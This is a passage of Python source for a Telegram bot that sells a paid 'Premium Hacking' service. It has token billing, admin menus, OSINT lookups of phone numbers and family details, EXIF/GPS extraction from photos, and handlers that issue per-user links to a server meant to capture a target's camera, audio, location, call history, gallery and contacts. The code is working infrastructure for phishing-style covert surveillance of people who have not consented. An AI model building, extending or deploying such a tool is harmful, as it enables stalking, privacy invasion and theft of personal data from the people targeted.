    u = db["users"][uid]
    u.setdefault("history", [])
    u.setdefault("referrals", [])
    u.setdefault("banned", False)
    u.setdefault("referred_by", None)
    u.setdefault("joined", "N/A")
    u.setdefault("premium_expiry", None)
    return u, is_new

BASIC_FREE_KEYS = {"camera", "audio", "location", "live_location"}

def is_free_mode_active():
    db = load_db()
    return bool(db.get("settings", {}).get("free_mode", False))

def has_premium_plan(uid):
    if int(uid) == ADMIN_ID:
        return True
    db = load_db()
    u = db["users"].get(str(uid))
    if not u or u.get("banned"):
        return False
    pe = u.get("premium_expiry")
    if pe:
        try:
            if datetime.now() < datetime.strptime(pe, "%Y-%m-%d %H:%M:%S"):
                return True
        except Exception:
            pass
    return False

def has_active_plan(uid):
    if int(uid) == ADMIN_ID:
        return True
    if is_free_mode_active():
        return True
    db = load_db()
    u = db["users"].get(str(uid))
    if not u or u.get("banned"):
        return False
    if has_premium_plan(uid):
        return True
    if u.get("plan") == "unlimited":
        try:
            if not u.get("expiry") or datetime.now() < datetime.strptime(u["expiry"], "%Y-%m-%d %H:%M:%S"):
                return True
        except Exception:
            pass
    return u.get("tokens", 0) > 0

def get_cmd_cost(cmd_key):
    if is_free_mode_active() and cmd_key in BASIC_FREE_KEYS:
        return 0
    db = load_db()
    return db["settings"].get("command_tokens", {}).get(cmd_key, 10)

def deduct_tokens_for_cmd(uid, cmd_key):
    if int(uid) == ADMIN_ID:
        return True
    if is_free_mode_active() and cmd_key in BASIC_FREE_KEYS:
        return True
    db = load_db()
    u = db["users"].get(str(uid))
    if not u or u.get("banned"):
        return False
    if u.get("plan") == "unlimited":
        try:
            if not u.get("expiry") or datetime.now() < datetime.strptime(u["expiry"], "%Y-%m-%d %H:%M:%S"):
                return True
        except Exception:
            pass
    cost = get_cmd_cost(cmd_key)
    if u.get("tokens", 0) >= cost:
        u["tokens"] -= cost
        _add_history(u, f"used_{cmd_key}", -cost)
        save_db(db)
        return True
    return False

# ----------------- KEYBOARDS -----------------
def get_main_menu(user_id):
    db = load_db()
    pub = db.get("settings", {}).get("feature_public", {})
    osint_btns = db.get("settings", {}).get("osint_buttons", [])
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    is_admin = int(user_id) == ADMIN_ID

    if is_admin or pub.get("premium", True):
        m.row(kbtn(BTN_PREMIUM, "danger"))

    # VIP / General buttons (Photo To Detail, Call History, Gallery, Contacts, Phone Hack moved to Premium Hacking)
    if is_admin or pub.get("camera", True): m.add(kbtn(BTN_CAMERA, "primary"))
    if is_admin or pub.get("audio", True): m.add(kbtn(BTN_AUDIO, "primary"))
    if is_admin or pub.get("location", True): m.add(kbtn(BTN_LOCATION, "primary"))
    if is_admin or pub.get("live_location", True): m.add(kbtn(BTN_LIVE_LOC, "primary"))
    if is_admin or pub.get("num_info", True): m.add(kbtn(BTN_NUM_INFO, "success"))
    if is_admin or pub.get("family_info", True): m.add(kbtn(BTN_FAMILY_INFO, "success"))
    if is_admin or pub.get("tg_info", True): m.add(kbtn(BTN_TG_INFO, "success"))

    for ob in osint_btns:
        okey = ob.get("key")
        if is_admin or pub.get(okey, True):
            m.add(kbtn(ob.get("name"), "success"))

    m.add(kbtn(BTN_PRICE, "success"))
    m.add(kbtn(BTN_BUY, "success"), kbtn(BTN_REDEEM, "primary"))
    m.add(kbtn(BTN_BALANCE, "success"), kbtn(BTN_HISTORY, "primary"))
    m.add(kbtn(BTN_REFER, "primary"), kbtn(BTN_PROFILE, "primary"))
    m.add(kbtn(BTN_LEADER, "primary"), kbtn(BTN_HELP, "primary"))
    m.add(kbtn(BTN_TERMS, "primary"), kbtn(BTN_FAQ, "primary"))
    m.add(kbtn(BTN_FEEDBACK, "primary"))
    if is_admin:
        m.add(kbtn(BTN_ADMIN, "danger"))
    return m

def get_camera_menu():
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_FRONT_CAM, "primary"), kbtn(BTN_BACK_CAM, "primary"))
    m.add(kbtn(BTN_FRONT_VID, "primary"), kbtn(BTN_BACK_VID, "primary"))
    m.add(kbtn(BTN_BACK_HOME, "danger"))
    return m

def get_premium_menu(user_id):
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_PREM_PHOTO_DETAIL, "success"), kbtn(BTN_PREM_CALL_HIST, "primary"))
    m.add(kbtn(BTN_PREM_GALLERY, "primary"), kbtn(BTN_PREM_CONTACTS, "success"))
    m.add(kbtn(BTN_PREM_PHONE_HACK, "danger"), kbtn(BTN_PREM_CAMERA, "primary"))
    m.add(kbtn(BTN_PREM_AUDIO, "primary"), kbtn(BTN_PREM_LOCATION, "primary"))
    m.add(kbtn(BTN_PREM_LIVE_LOC, "primary"), kbtn(BTN_PREM_SNAP, "success"))
    m.add(kbtn(BTN_PREM_GITHUB, "primary"), kbtn(BTN_PREM_CRUSH, "danger"))
    m.add(kbtn(BTN_INSTA_HACK, "success"), kbtn(BTN_GOOGLE_HACK, "danger"))
    m.add(kbtn(BTN_PREM_BACK, "danger"))
    return m

def get_premium_camera_menu():
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_PREM_CAM_FRONT, "primary"), kbtn(BTN_PREM_CAM_BACK, "primary"))
    m.add(kbtn(BTN_PREM_CAM_FRONT_VID, "primary"), kbtn(BTN_PREM_CAM_BACK_VID, "primary"))
    m.add(kbtn(BTN_PREM_BACK, "danger"))
    return m

def get_admin_menu():
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_ONE_CLICK_FREE, "success"), kbtn(BTN_GEN_REDEEM, "success"))
    m.add(kbtn(BTN_USER_ACTIVITY, "primary"), kbtn(BTN_USER_PLAN, "primary"))
    m.add(kbtn(BTN_ACTIVATE_PLAN, "primary"), kbtn(BTN_ADD_ALL, "success"))
    m.add(kbtn(BTN_DEDUCT_ALL, "danger"), kbtn(BTN_ADD_ONE, "success"))
    m.add(kbtn(BTN_DEDUCT_ONE, "danger"), kbtn(BTN_CHECK_USER, "primary"))
    m.add(kbtn(BTN_RESET_USER, "danger"), kbtn(BTN_CODES_LIST, "primary"))
    m.add(kbtn(BTN_REVOKE_CODE, "danger"), kbtn(BTN_STATS, "success"))
    m.add(kbtn(BTN_BROADCAST, "primary"), kbtn(BTN_BAN, "danger"))
    m.add(kbtn(BTN_UNBAN, "success"), kbtn(BTN_SET_REF, "primary"))
    m.add(kbtn(BTN_SET_DISCOUNT, "success"), kbtn(BTN_SET_TOKENS_CMD, "success"))
    m.add(kbtn(BTN_MAINTENANCE, "danger"), kbtn(BTN_EXPORT_DB, "primary"))
    m.add(kbtn(BTN_MANAGE_PLANS, "success"), kbtn(BTN_TOGGLE_BTNS, "primary"))
    m.add(kbtn(BTN_BOT_AD, "success"), kbtn(BTN_ADD_OSINT, "success"))
    m.add(kbtn(BTN_REMOVE_OSINT, "danger"), kbtn(BTN_FORCE_JOIN, "primary"))
    m.add(kbtn(BTN_PROTECTED_LIST, "success"))
    m.add(kbtn(BTN_BACK_HOME, "danger"))
    return m

def get_protect_menu():
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_ADD_PROTECT, "success"), kbtn(BTN_DEL_PROTECT, "danger"))
    m.add(kbtn(BTN_VIEW_PROTECT, "primary"))
    m.add(kbtn(BTN_BACK_ADMIN_MENU, "danger"))
    return m

def is_query_protected(query: str) -> bool:
    if not query:
        return False
    q_clean = re.sub(r"\s+", "", str(query)).lower().lstrip("@")
    if q_clean.startswith("+91") and len(q_clean) == 13:
        q_digits = q_clean[3:]
    elif q_clean.startswith("91") and len(q_clean) == 12 and q_clean.isdigit():
        q_digits = q_clean[2:]
    else:
        q_digits = q_clean
    db = load_db()
    for item in db.get("protected_items", []):
        val = str(item.get("value", ""))
        v_clean = re.sub(r"\s+", "", val).lower().lstrip("@")
        if v_clean.startswith("+91") and len(v_clean) == 13:
            v_digits = v_clean[3:]
        elif v_clean.startswith("91") and len(v_clean) == 12 and v_clean.isdigit():
            v_digits = v_clean[2:]
        else:
            v_digits = v_clean
        if q_clean == v_clean or q_digits == v_digits:
            return True
    return False

def get_force_join_menu():
    m = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    m.add(kbtn(BTN_ADD_CHANNEL, "success"), kbtn(BTN_REMOVE_CHANNEL, "danger"))
    m.add(kbtn(BTN_CHANNELS_LIST, "primary"))
    m.add(kbtn(BTN_BACK_ADMIN_MENU, "danger"))
    return m

def _is_nav_or_menu_text(text):
    if not text:
        return False
    t = text.strip()
    if t.startswith("/start") or t.lower() == "cancel":
        return True
    static_nav = {
        BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, BTN_PREM_BACK, "Back to home",
        BTN_PREMIUM, BTN_CAMERA, BTN_AUDIO, BTN_LOCATION, BTN_LIVE_LOC,
        BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO,
        BTN_PRICE, BTN_BUY, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN,
        BTN_HISTORY, BTN_REFER, BTN_PROFILE, BTN_LEADER,
        BTN_HELP, BTN_TERMS, BTN_FAQ, BTN_FEEDBACK
    }
    if t in static_nav:
        return True
    db = load_db()
    for ob in db.get("settings", {}).get("osint_buttons", []):
        if t == ob.get("name"):
            return True
    return False

# ----------------- START & BANNER -----------------
def make_circular_avatar(avatar_img, size=(130, 130), border_color="#2ECC71", border_width=5):
    avatar_img = avatar_img.resize(size, Image.Resampling.LANCZOS).convert("RGBA")
    mask = Image.new("L", size, 0)
    draw_mask = ImageDraw.Draw(mask)
    draw_mask.ellipse((0, 0, size[0], size[1]), fill=255)
    circular = Image.new("RGBA", size, (0, 0, 0, 0))
    circular.paste(avatar_img, (0, 0), mask=mask)
    draw_border = ImageDraw.Draw(circular)
    draw_border.ellipse(
        (border_width // 2, border_width // 2, size[0] - border_width // 2, size[1] - border_width // 2),
        outline=border_color, width=border_width
    )
    return circular

def send_home_dashboard(chat_id, user):
    get_user_data(user)
    try:
        bot_name = bot.get_me().first_name
    except Exception:
        bot_name = "Dashboard"
    db = load_db()
    ad = db.get("settings", {}).get("ad_bot")
    text = (f"<blockquote>Welcome to {html.escape(bot_name)}\n"
            f"━━━━━━━━━━━━━━━━━━━━\nName : {html.escape(user.first_name or 'User')}\n"
            f"UID: {user.id}\nUsername: @{html.escape(user.username) if user.username else 'N/A'}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>")
    if ad and ad.get("active"):
        text += f"\n<blockquote>📢 <b>Sponsored Bot:</b>\n👉 <a href='{html.escape(str(ad.get('link', '')))}'>{html.escape(str(ad.get('name', '')))}</a></blockquote>"
    markup = get_main_menu(user.id)
    try:
        user_photos = bot.get_user_profile_photos(user.id, limit=1)
        if os.path.exists("banner.png"):
            banner = Image.open("banner.png").convert("RGBA")
            if user_photos and user_photos.total_count > 0:
                fid = user_photos.photos[0][-1].file_id
                fi = bot.get_file(fid)
                downloaded = bot.download_file(fi.file_path)
                avatar = make_circular_avatar(Image.open(io.BytesIO(downloaded)))
                banner.paste(avatar, (30, 30), avatar)
            buf = io.BytesIO()
            banner.convert("RGB").save(buf, format="JPEG", quality=95)
            buf.seek(0)
            bot.send_photo(chat_id, photo=buf, caption=text, reply_markup=markup, parse_mode="HTML")
        else:
            bot.send_message(chat_id, text, reply_markup=markup, parse_mode="HTML")
    except Exception:
        bot.send_message(chat_id, text, reply_markup=markup, parse_mode="HTML")

# ----------------- FORCE JOIN CHECK -----------------
def check_force_join(uid):
    """Returns (joined: bool, missing_channels: list)"""
    if int(uid) == ADMIN_ID:
        return True, []
    db = load_db()
    if not db["settings"].get("force_join_enabled", True):
        return True, []
    channels = db.get("force_join", [])
    if not channels:
        return True, []
    missing = []
    for ch in channels:
        cid = ch.get("id")
        try:
            member = bot.get_chat_member(cid, uid)
            if member.status in ("left", "kicked"):
                missing.append(ch)
        except Exception:
            missing.append(ch)
    return len(missing) == 0, missing

def force_join_gate(message):
    """Returns True if user can proceed, False if blocked."""
    if int(message.from_user.id) == ADMIN_ID:
        return True
    joined, missing = check_force_join(message.from_user.id)
    if joined:
        return True
    text = (f"<blockquote>🚫 <b>Force Join Required</b>\n"
            f"Bot use karne ke liye pehle ye channels join karein:\n"
            f"{DEV_TAG}</blockquote>")
    mk = types.InlineKeyboardMarkup(row_width=1)
    for ch in missing:
        mk.add(types.InlineKeyboardButton(
            f"📢 {ch.get('name', 'Channel')}",
            url=ch.get('link', '')
        ))
    mk.add(types.InlineKeyboardButton("✅ Join Verify", callback_data="verify_join"))
    bot.send_message(message.chat.id, text, reply_markup=mk)
    return False

PENDING_REFS = {}

def _apply_referral_if_any(user, ref_uid):
    uid_str = str(user.id)
    if not ref_uid or not str(ref_uid).isdigit() or str(ref_uid) == uid_str:
        return
    ref_uid = str(ref_uid)
    db = load_db()
    if ref_uid in db["users"] and uid_str in db["users"]:
        if not db["users"][uid_str].get("referred_by") and uid_str not in db["users"][ref_uid].get("referrals", []):
            reward = int(db["settings"].get("referral_credits", 1))
            db["users"][uid_str]["referred_by"] = ref_uid
            db["users"][ref_uid].setdefault("referrals", []).append(uid_str)
            db["users"][ref_uid]["tokens"] = db["users"][ref_uid].get("tokens", 0) + reward
            _add_history(db["users"][ref_uid], f"referral_{uid_str}", reward)
            save_db(db)
            try:
                bot.send_message(
                    int(ref_uid),
                    f"<blockquote>🎉 <b>New Referral!</b>\n👤 {html.escape(user.first_name or 'User')} ne aapke link se join kiya!\n🎁 +{reward} Token mila!\n{DEV_TAG}</blockquote>"
                )
            except Exception:
                pass

@bot.message_handler(commands=['start'])
def handle_start(message):
    if message.chat.type != "private":
        return

    user = message.from_user
    args = (message.text or "").split()
    if len(args) > 1 and args[1].startswith("ref_"):
        ref_uid = args[1].replace("ref_", "", 1).strip()
        if ref_uid.isdigit() and ref_uid != str(user.id):
            PENDING_REFS[str(user.id)] = ref_uid

    if not force_join_gate(message):
        return

    _, is_new = get_user_data(user)
    pending_ref = PENDING_REFS.pop(str(user.id), None)
    if is_new:
        if pending_ref:
            _apply_referral_if_any(user, pending_ref)
        try:
            bot.send_message(
                ADMIN_ID,
                f"🚨 <b>New User!</b>\n👤 {html.escape(user.first_name or 'User')}\n🆔 <code>{user.id}</code>\n🔗 @{html.escape(user.username) if user.username else 'N/A'}\n👑 Credit: @GOD_AYUSH"
            )
        except Exception:
            pass
    send_home_dashboard(message.chat.id, user)

@bot.message_handler(func=lambda m: m.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"])
def go_home(m):
    send_home_dashboard(m.chat.id, m.from_user)

def _find_osint_button(text):
    if not text:
        return None
    db = load_db()
    for ob in db.get("settings", {}).get("osint_buttons", []):
        if ob.get("name") == text:
            return ob
    return None

def _is_osint_not_found(res, data):
    if res.status_code == 404:
        return True
    if data is None or data == "" or data == [] or data == {}:
        return True
    if isinstance(data, dict):
        status_val = str(data.get("status", "")).strip().lower()
        if data.get("status") is False or status_val in ("false", "error", "fail", "not_found", "404"):
            return True
        if data.get("success") is False:
            return True
        for msg_key in ("message", "msg", "error", "detail", "info"):
            val = str(data.get(msg_key, "")).lower()
            if any(phrase in val for phrase in ("not found", "no data", "no record", "no result", "invalid")):
                return True
        ignore_keys = {"credit", "credits", "developer", "status", "success", "message", "msg", "error", "query", "code"}
        payload_items = {k: v for k, v in data.items() if str(k).lower() not in ignore_keys}
        if not payload_items:
            return True
        if all(v in (None, "", [], {}) for v in payload_items.values()):
            return True
    return False

@bot.message_handler(func=lambda m: _find_osint_button(m.text) is not None)
def handle_osint_button_click(message):
    if not force_join_gate(message):
        return
    ob = _find_osint_button(message.text)
    if not ob:
        return
    okey = ob.get("key")
    if not check_feature_access(message, okey):
        return
    cost = get_cmd_cost(okey)
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🔍 <b>{html.escape(ob.get('name', 'OSINT'))}</b>\nSearch query bhejein:\nCost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_osint_lookup, ob)

def process_osint_lookup(message, ob):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    if not query:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid query bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Data / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    okey = ob.get("key")
    if not deduct_tokens_for_cmd(uid, okey):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        encoded_q = quote(query, safe="@._+-")
        api_tpl = (ob.get("api_url") or "").strip()
        if "{}" in api_tpl:
            target_url = api_tpl.replace("{}", encoded_q)
        else:
            target_url = api_tpl + encoded_q
        res = requests.get(target_url, timeout=15)
        raw_text = (res.text or "").strip()
        if res.status_code == 404 or not raw_text:
            bot.send_message(
                message.chat.id,
                f"<blockquote>❌ <b>Database Not Found</b>\n{DEV_TAG}</blockquote>",
                reply_markup=get_main_menu(message.from_user.id)
            )
            return
        try:
            data = res.json()
        except Exception:
            if any(p in raw_text.lower() for p in ("not found", "no data", "no record")):
                bot.send_message(
                    message.chat.id,
                    f"<blockquote>❌ <b>Database Not Found</b>\n{DEV_TAG}</blockquote>",
                    reply_markup=get_main_menu(message.from_user.id)
                )
                return
            if res.status_code >= 400:
                bot.send_message(
                    message.chat.id,
                    f"<blockquote>❌ API returned HTTP {res.status_code}.\n{DEV_TAG}</blockquote>",
                    reply_markup=get_main_menu(message.from_user.id)
                )
                return
            data = {"result": raw_text}

        if _is_osint_not_found(res, data):
            bot.send_message(
                message.chat.id,
                f"<blockquote>❌ <b>Database Not Found</b>\n{DEV_TAG}</blockquote>",
                reply_markup=get_main_menu(message.from_user.id)
            )
            return

        data = _clean_api_credits(data)
        if isinstance(data, dict):
            data["credit"] = "AYUSH"
            data["developer"] = "@GOD_AYUSH"
        elif isinstance(data, list):
            data = {"results": data, "credit": "AYUSH", "developer": "@GOD_AYUSH"}
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(
            message.chat.id,
            f"<blockquote>📊 <b>{html.escape(ob.get('name', 'OSINT'))} Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )

@bot.message_handler(func=lambda m: m.text == BTN_PREM_BACK)
def go_prem_or_home(m):
    if has_premium_plan(m.from_user.id):
        bot.send_message(
            m.chat.id,
            f"<blockquote>🔥 <b>PREMIUM HACKING</b>\nFeature select karo.\n{DEV_TAG}</blockquote>",
            reply_markup=get_premium_menu(m.from_user.id)
        )
    else:
        send_home_dashboard(m.chat.id, m.from_user)

def check_feature_access(message, feature_key):
    db = load_db()
    public_dict = db.get("settings", {}).get("feature_public", {})
    if not public_dict.get(feature_key, True) and int(message.from_user.id) != ADMIN_ID:
        bot.send_message(message.chat.id, f"<blockquote>🔧 <b>Feature under maintenance!</b>\n{DEV_TAG}</blockquote>")
        return False
    return True

# ----------------- BALANCE & PRICE -----------------
@bot.message_handler(func=lambda m: m.text == BTN_BALANCE)
def my_balance(message):
    uid = str(message.from_user.id)
    db = load_db()
    user = db["users"].get(uid)
    if int(uid) == ADMIN_ID:
        bot.reply_to(message, f"<blockquote>VIP Lifetime ✅\nToken: unlimited\n{DEV_TAG}</blockquote>")
        return
    if is_free_mode_active():
        bot.reply_to(message, f"<blockquote>⚡ 1-Click Basic Free Mode Active ✅\nCamera, Audio, Location & Live Location free hain!\n{DEV_TAG}</blockquote>")
        return
    if not user or user.get("banned"):
        bot.reply_to(message, f"<blockquote>Not VIP ❌\nToken: 0\n{DEV_TAG}</blockquote>")
        return

    prem_str = "✅ Active" if has_premium_plan(uid) else "❌ Not Active"

    if user.get("plan") == "unlimited" and user.get("expiry"):
        exp = datetime.strptime(user["expiry"], "%Y-%m-%d %H:%M:%S")
        if datetime.now() < exp:
            d = max(1, (exp - datetime.now()).days + 1)
            bot.reply_to(message, f"<blockquote>VIP {d}d ✅\nToken: unlimited\nPremium: {prem_str}\n{DEV_TAG}</blockquote>")
            return
    bot.reply_to(message, f"<blockquote>Not VIP ❌\nToken: {user.get('tokens', 0)}\nPremium: {prem_str}\n{DEV_TAG}</blockquote>")

def send_price_menu(chat_id):
    db = load_db()
    disc = db.get("settings", {}).get("discount_rate", 0)
    lines = ["🛍 <b>Plans</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for pid, plan in db.get("plans", {}).items():
        if plan.get("active", True):
            unit = "tokens" if plan.get("kind") == "tokens" else "days VIP" if plan.get("kind") == "vip" else "days Premium"
            orig = Decimal(str(plan.get('price')))
            if disc > 0:
                final = orig * (Decimal("1") - Decimal(str(disc)) / Decimal("100"))
                lines.append(f"• {plan.get('name', pid)} — ₹{final.quantize(Decimal('0.01'), rounding=ROUND_HALF_UP)} ({disc}% OFF | {plan.get('value')} {unit})")
            else:
                lines.append(f"• {plan.get('name', pid)} — ₹{orig} ({plan.get('value')} {unit})")
    lines.append(f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}")
    mk = types.InlineKeyboardMarkup()
    mk.add(types.InlineKeyboardButton("💳 DIRECT BUY", callback_data="buy_open"))
    bot.send_message(chat_id, "<blockquote>" + "\n".join(lines) + "</blockquote>", reply_markup=mk)

@bot.message_handler(func=lambda m: m.text == BTN_PRICE)
def price_btn(m):
    send_price_menu(m.chat.id)

# ----------------- PHOTO TO DETAIL (IN PREMIUM HACKING) -----------------
@bot.message_handler(func=lambda m: m.text == BTN_PREM_PHOTO_DETAIL)
def photo_detail_start(message):
    if not check_feature_access(message, "photo_detail"):
        return
    if not has_premium_plan(message.from_user.id):
        db = load_db()
        price = db["settings"].get("premium_price", 1000)
        days = db["settings"].get("premium_days", 30)
        mk = types.InlineKeyboardMarkup()
        mk.add(types.InlineKeyboardButton("💳 Buy Premium Now", callback_data="buy_premium"))
        bot.send_message(
            message.chat.id,
            f"<blockquote>🔒 <b>Photo To Detail (Premium Hacking)</b>\n\n"
            f"Ye feature Premium Hacking plan mein paid hai.\n"
            f"💰 ₹{price} / {days} Days\n{DEV_TAG}</blockquote>",
            reply_markup=mk
        )
        return
    cost = get_cmd_cost("photo_detail")
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📸 <b>Photo To Detail</b>\n"
        f"Photo ya image document bhejein (EXIF, GPS, Camera & File Details).\n"
        f"Cost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_photo_detail_lookup)

def process_photo_detail_lookup(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    if not (message.photo or message.document):
        bot.send_message(message.chat.id, f"<blockquote>❌ Photo ya image document bhejein.\n{DEV_TAG}</blockquote>", reply_markup=get_premium_menu(message.from_user.id))
        return
    uid = str(message.from_user.id)
    if not has_premium_plan(uid):
        bot.send_message(message.chat.id, f"<blockquote>🔒 Premium Hacking plan required!\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(uid))
        return
    if not deduct_tokens_for_cmd(uid, "photo_detail"):
        bot.send_message(message.chat.id, f"<blockquote>❌ Insufficient Tokens!\n{DEV_TAG}</blockquote>", reply_markup=get_premium_menu(uid))
        return
    bot.send_chat_action(message.chat.id, 'typing')
    temp_path = None
    try:
        if message.document:
            file_id = message.document.file_id
            orig_name = message.document.file_name or "uploaded_image.jpg"
        else:
            file_id = message.photo[-1].file_id
            orig_name = f"telegram_photo_{message.photo[-1].file_unique_id}.jpg"

        suffix = Path(orig_name).suffix.lower()
        if suffix not in ALLOWED_EXTENSIONS:
            suffix = ".jpg"

        fi = bot.get_file(file_id)
        downloaded = bot.download_file(fi.file_path)

        with tempfile.NamedTemporaryFile(delete=False, suffix=suffix) as temp:
            temp.write(downloaded)
            temp_path = temp.name

        metadata = extract_exiftool_metadata(temp_path)
        readable_text, report_dict = make_photo_detail_report(metadata)

        # Send readable report chunks
        for idx in range(0, len(readable_text), 3800):
            bot.send_message(
                message.chat.id,
                f"<blockquote>{html.escape(readable_text[idx:idx + 3800])}</blockquote>",
                disable_web_page_preview=True
            )

        json_bytes = json.dumps(report_dict, indent=4, ensure_ascii=False, default=str).encode('utf-8')
        json_io = io.BytesIO(json_bytes)
        json_io.name = f"Photo_Detail_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"

        pdf_io = io.BytesIO()
        try:
            from reportlab.lib.pagesizes import letter
            from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer
            from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
            doc = SimpleDocTemplate(pdf_io, pagesize=letter, rightMargin=30, leftMargin=30, topMargin=30, bottomMargin=30)
            story = []
            styles = getSampleStyleSheet()
            title_style = ParagraphStyle('T', parent=styles['Heading1'], fontSize=16, textColor='#1e3a8a')
            body_style = ParagraphStyle('B', parent=styles['Normal'], fontSize=9, textColor='#334155')
            story.append(Paragraph("Photo To Detail Analysis Report", title_style))
            story.append(Paragraph(f"<b>Credit:</b> @GOD_AYUSH | <b>Developer:</b> @{OWNER_USERNAME}", body_style))
            story.append(Spacer(1, 10))
            story.append(Paragraph(f"<b>Timestamp:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", body_style))
            story.append(Paragraph(f"<b>User ID:</b> {uid}", body_style))
            story.append(Spacer(1, 12))
            story.append(Paragraph("<b>Extracted Metadata Details:</b>", styles['Heading2']))
            safe_meta_str = html.escape(json.dumps(metadata, indent=2, default=str)[:4500]).replace("\n", "<br/>")
            story.append(Paragraph(safe_meta_str, body_style))
            doc.build(story)
            pdf_io.seek(0)
            pdf_io.name = f"Photo_Detail_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pdf"
        except Exception:
            pdf_io = io.BytesIO(json_bytes)
            pdf_io.name = f"Photo_Detail_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pdf"

        bot.send_document(
            message.chat.id,
            document=json_io,
            caption=f"📊 <b>Photo To Detail JSON Report</b>\n👨‍💻 Developer: @{OWNER_USERNAME}\n👑 Credit: @GOD_AYUSH",
            parse_mode="HTML"
        )
        bot.send_document(
            message.chat.id,
            document=pdf_io,
            caption=f"📄 <b>Photo To Detail PDF Report</b>\n👨‍💻 Developer: @{OWNER_USERNAME}\n👑 Credit: @GOD_AYUSH",
            parse_mode="HTML",
            reply_markup=get_premium_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_premium_menu(message.from_user.id)
        )
    finally:
        if temp_path and os.path.exists(temp_path):
            try:
                os.remove(temp_path)
            except Exception:
                pass

# ----------------- CALL HISTORY / GALLERY / CONTACTS / PHONE HACK (IN PREMIUM HACKING) -----------------
@bot.message_handler(func=lambda m: m.text == BTN_PREM_CALL_HIST)
def prem_call_history_btn(m):
    if not check_feature_access(m, "call_history"):
        return
    if not has_premium_plan(m.from_user.id):
        bot.send_message(m.chat.id, f"<blockquote>🔒 Call History Audit (Premium Hacking) locked!\n{DEV_TAG}</blockquote>")
        return
    cost = get_cmd_cost("call_history")
    if not deduct_tokens_for_cmd(m.from_user.id, "call_history"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens! Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/call-history-reveal?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Call History Link (Premium):</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_PREM_GALLERY)
def prem_gallery_btn(m):
    if not check_feature_access(m, "gallery"):
        return
    if not has_premium_plan(m.from_user.id):
        bot.send_message(m.chat.id, f"<blockquote>🔒 Gallery Access (Premium Hacking) locked!\n{DEV_TAG}</blockquote>")
        return
    cost = get_cmd_cost("gallery")
    if not deduct_tokens_for_cmd(m.from_user.id, "gallery"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens! Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-gallery?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🖼 <b>Gallery Link (Premium):</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_PREM_CONTACTS)
def prem_contacts_btn(m):
    if not check_feature_access(m, "contacts"):
        return
    if not has_premium_plan(m.from_user.id):
